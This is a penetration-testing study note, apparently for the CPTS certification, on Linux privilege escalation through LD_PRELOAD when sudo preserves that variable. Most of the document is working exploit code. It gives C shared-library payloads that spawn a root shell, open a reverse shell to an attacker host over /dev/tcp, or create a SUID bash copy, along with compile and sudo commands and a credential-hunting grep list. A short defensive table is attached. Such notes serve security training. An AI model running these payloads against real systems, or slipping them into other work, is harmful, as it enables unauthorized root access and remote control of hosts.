```markdown
---
tags:
  - cpts
  - penetration-testing
  - "ld_preload"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# 📚 Shared Libraries (LD_PRELOAD)

> **🎯 Objective:** Understand and exploit the LD_PRELOAD environment variable for privilege escalation.

---

## 📋 Overview

The `LD_PRELOAD` environment variable allows loading custom shared libraries before program execution. This can be exploited to escalate privileges when combined with sudo configurations that preserve environment variables.

**Key Concepts:**
- `LD_PRELOAD`
- Sudo configuration
- Shared library injection

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo -l
```

### Service-Specific Enumeration
```bash
ldd /bin/ls
ldd /usr/sbin/apache2
echo $LD_PRELOAD
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `root.c` / `revshell.c` / `suid.c` | Malicious library code |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| `env_keep+=LD_PRELOAD` in sudoers configuration | Immediate privilege escalation possible | Critical |

### Misconfiguration Checklist
- [ ] Check for `env_keep+=LD_PRELOAD` in sudoers configuration.
- [ ] Verify availability of GCC compiler on the target system.
- [ ] Ensure write permissions in accessible directories.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Privilege Escalation via LD_PRELOAD
```bash
# Create malicious shared library code
cat > root.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
EOF

# Compile as shared library
gcc -fPIC -shared -o root.so root.c -nostartfiles

# Verify compilation
file root.so

# Execute privilege escalation
sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart
```

### Attack Vector 2: Reverse Shell via LD_PRELOAD
```bash
cat > revshell.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    system("bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1'");
}
EOF

gcc -fPIC -shared -o revshell.so revshell.c -nostartfiles
sudo LD_PRELOAD=/tmp/revshell.so /allowed/sudo/command
```

### Attack Vector 3: SUID Binary Creation via LD_PRELOAD
```bash
cat > suid.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash");
}
EOF

gcc -fPIC -shared -o suid.so suid.c -nostartfiles
sudo LD_PRELOAD=/tmp/suid.so /allowed/sudo/command
/tmp/rootbash -p  # Execute SUID bash
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use the compiled malicious library to escalate privileges
sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart
id
cat /root/ld_preload/flag.txt
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
LD_PRELOAD -> Sudo Configuration -> Malicious Library Compilation -> Privilege Escalation
```

> [!SUCCESS] LD_PRELOAD Rule of Thumb
> Check for `env_keep+=LD_PRELOAD` in sudoers configuration to identify potential privilege escalation vectors.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Exploitation via LD_PRELOAD | Monitor sudo logs for suspicious commands and environment variables. | Remove or restrict `env_keep+=LD_PRELOAD` in sudoers configuration. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Check for `env_keep+=LD_PRELOAD` in sudoers to identify potential vulnerabilities.
> 2. Use GCC compiler to create and compile malicious shared libraries.
> 3. Execute privilege escalation with the compiled library using a vulnerable sudo command.

---

## 🔗 Related Topics

- [[Sudo Configuration]]
- [[Shared Libraries]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: `LD_PRELOAD`
- [ ] CTF Challenge: `Exploit LD_PRELOAD Vulnerability`
- [ ] Reproduce exploit manually without tools
```